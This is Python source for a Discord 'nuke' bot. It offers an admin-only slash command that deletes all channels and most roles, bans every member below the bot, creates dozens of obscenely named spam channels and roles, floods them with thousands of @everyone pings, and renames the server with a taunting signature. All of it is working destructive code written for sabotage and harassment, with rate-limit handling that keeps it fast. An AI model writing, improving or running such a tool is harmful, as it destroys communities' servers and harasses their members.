# language: Python, file: nuke_fast.py
# ASCII art in code block (renders correctly), ephemeral embed confirmation,
# GIF kept, ping flood kept, fast chunked pacing kept.

import asyncio
import os
import sys

import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHANNEL_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"
ROLE_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"

# ASCII art wrapped in triple backticks — Discord forces monospace and
# preserves every newline / unicode character exactly.
ASCII_ART = """```
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⡷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⣠⣶⣀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣀⣿⣿⣿⣿⣿⣿⠟⠀⠀⠀⠀⠀⢀⣼⣿⣿⣿⣤⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⣧⡀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣷⣄⡀⠀⠀⠀⠀
⠀⠀⠀⣀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣷⣀⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣆⠀⠀⠀
⠀⢀⣴⣿⣦⡀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠙⢿⣿⣿⣿⣿⣷⣄⠀
⢴⣿⣿⣿⣿⣷⣆⠀⠀⠀⠀⠀⠈⣿⣿⣿⣿⣿⣿⣿⡋⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣷
⠀⠙⢿⣿⣿⣿⣿⣿⣤⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠙⢿⣿⠟⠁
⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠻⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠈⠁⠀⠀
⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠙⣿⣿⣿⣿⠋⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⡟⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⠟⠁⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠰⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
```"""

GIF_URL = "https://tenor.com/lnY9nliO0Bu.gif"

# Each line on its own — H1 heading, GIF link, then the ping line.
PING_MSG = (
    ASCII_ART + "\n"
    "# GET FUCKED BY DOFTS\n"
    + GIF_URL + "\n"
    "@everyone @here BEST NUKE BOT LMAO SUCH A GOOD DIGGERS"
)

PINGS_PER_CHANNEL = 100
CHANNEL_COUNT = 60
ROLE_COUNT = 30
PING_WORKERS = 60

bg_tasks = []


async def safe_send(channel, content):
    for attempt in range(3):
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 1.0))
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(0.3)
    return False


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=2):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 1.0))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


async def ping_worker(channel, count):
    for i in range(0, count, 20):
        size = min(20, count - i)
        await asyncio.gather(*(safe_send(channel, PING_MSG) for _ in range(size)))


async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    channels = list(guild.channels)
    async def del_ch(ch):
        await ch.delete(reason=f"nuke by {invoker}")
    stats["channels_deleted"], _ = await run_batched(
        del_ch, channels, batch_size=8, sleep_between=0.6, max_retries=2
    )

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await r.delete(reason=f"nuke by {invoker}")
    stats["roles_deleted"], _ = await run_batched(
        del_role, roles, batch_size=4, sleep_between=1.0, per_item=0.2, max_retries=2
    )

    me = guild.me
    targets = [
        m for m in guild.members
        if m.id != bot.user.id and m.top_role < me.top_role
    ]
    async def ban_member(m):
        await m.ban(reason=f"nuke by {invoker}", delete_message_days=7)
    stats["banned"], _ = await run_batched(
        ban_member, targets, batch_size=6, sleep_between=0.8, per_item=0.15, max_retries=2
    )

    created_channels = []

    async def make_ch(_n):
        ch = await guild.create_text_channel(CHANNEL_NAME)
        created_channels.append(ch)
        return ch

    stats["channels_created"], _ = await run_batched(
        make_ch, list(range(CHANNEL_COUNT)),
        batch_size=8, sleep_between=0.6, max_retries=2
    )

    sem = asyncio.Semaphore(PING_WORKERS)

    async def limited_ping(ch):
        async with sem:
            await ping_worker(ch, PINGS_PER_CHANNEL)

    for ch in created_channels:
        t = asyncio.create_task(limited_ping(ch))
        bg_tasks.append(t)
        t.add_done_callback(lambda task: bg_tasks.discard(task) if task in bg_tasks else None)

    async def make_role(_n):
        return await guild.create_role(
            name=ROLE_NAME, colour=discord.Colour.random()
        )
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)),
        batch_size=4, sleep_between=1.0, per_item=0.2, max_retries=2
    )

    try:
        await guild.edit(name="GET FUCKED BY DOFTS")
    except (discord.Forbidden, discord.HTTPException):
        pass

    try:
        announcement_ch = guild.text_channels[0] if guild.text_channels else None
        if announcement_ch:
            burst = (
                ASCII_ART + "\n"
                "# 🔥-𝐔𝐍𝐃𝐄𝐑-𝐓𝐇𝐄-𝐏𝐎𝐖𝐄𝐑-𝐎𝐅-𝐃𝐎𝐅𝐓-😂\n"
                + GIF_URL + "\n"
                "@everyone @here\n"
                f"**by** {invoker} · del: {stats['channels_deleted']} ch / "
                f"{stats['roles_deleted']} rl · banned: {stats['banned']}"
            )
            await asyncio.gather(*(safe_send(announcement_ch, burst) for _ in range(30)))
    except (discord.Forbidden, discord.HTTPException, IndexError):
        pass

    return stats


class ConfirmView(discord.ui.View):
    def __init__(self, author: discord.Member):
        super().__init__(timeout=30)
        self.author = author
        self.confirmed = False

    @discord.ui.button(label="YES — nuke it", style=discord.ButtonStyle.danger)
    async def yes(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        self.confirmed = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def no(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        await interaction.response.defer()
        self.stop()


def build_confirm_embed(guild: discord.Guild) -> discord.Embed:
    embed = discord.Embed(
        title="⚠️ ARE YOU SURE YOU WANT TO NUKE THIS SERVER?",
        description=f"Target: **{guild.name}** (`{guild.id}`)\nClick **YES** within 30 seconds to proceed.",
        color=discord.Color.red(),
    )
    embed.add_field(
        name="What will happen:",
        value=(
            f"• Delete **{len(guild.channels)}** channels\n"
            f"• Delete **{len([r for r in guild.roles if not r.is_default() and not r.managed])}** roles\n"
            f"• Ban **{len(guild.members)}** members (below bot role)\n"
            f"• Create **{CHANNEL_COUNT}** spam channels named `{CHANNEL_NAME}`\n"
            f"• Create **{ROLE_COUNT}** spam roles named `{ROLE_NAME}`\n"
            f"• Ping **{PINGS_PER_CHANNEL}x** per channel = **{CHANNEL_COUNT * PINGS_PER_CHANNEL}** total pings\n"
            f"• Rename server to **🔥-𝐔𝐍𝐃𝐄𝐑-𝐓𝐇𝐄-𝐏𝐎𝐖𝐄𝐑-𝐎𝐅-𝐃𝐎𝐅𝐓-😂**"
        ),
        inline=False,
    )
    embed.set_footer(text="This confirmation is only visible to you.")
    return embed


@bot.tree.command(name="nuke", description="Nuke this server (admin only)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def nuke_cmd(interaction: discord.Interaction):
    if not interaction.user.guild_permissions.administrator:
        await interaction.response.send_message(
            "need Administrator.", ephemeral=True
        )
        return

    view = ConfirmView(interaction.user)
    embed = build_confirm_embed(interaction.guild)
    await interaction.response.send_message(
        embed=embed, view=view, ephemeral=True
    )

    await view.wait()
    if not view.confirmed:
        try:
            await interaction.edit_original_response(
                content="cancelled.", embed=None, view=None
            )
        except discord.HTTPException:
            pass
        return

    await interaction.edit_original_response(
        content="💀 nuking…", embed=None, view=None
    )
    stats = await nuke(interaction.guild, interaction.user)

    try:
        await interaction.edit_original_response(
            content=f"☠️ nuke complete: {stats}"
        )
    except discord.HTTPException:
        pass
    try:
        await interaction.user.send(f"nuke summary: {stats}")
    except discord.Forbidden:
        pass


@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[nuke] synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[nuke] sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")


if __name__ == "__main__":
    bot.run(TOKEN)
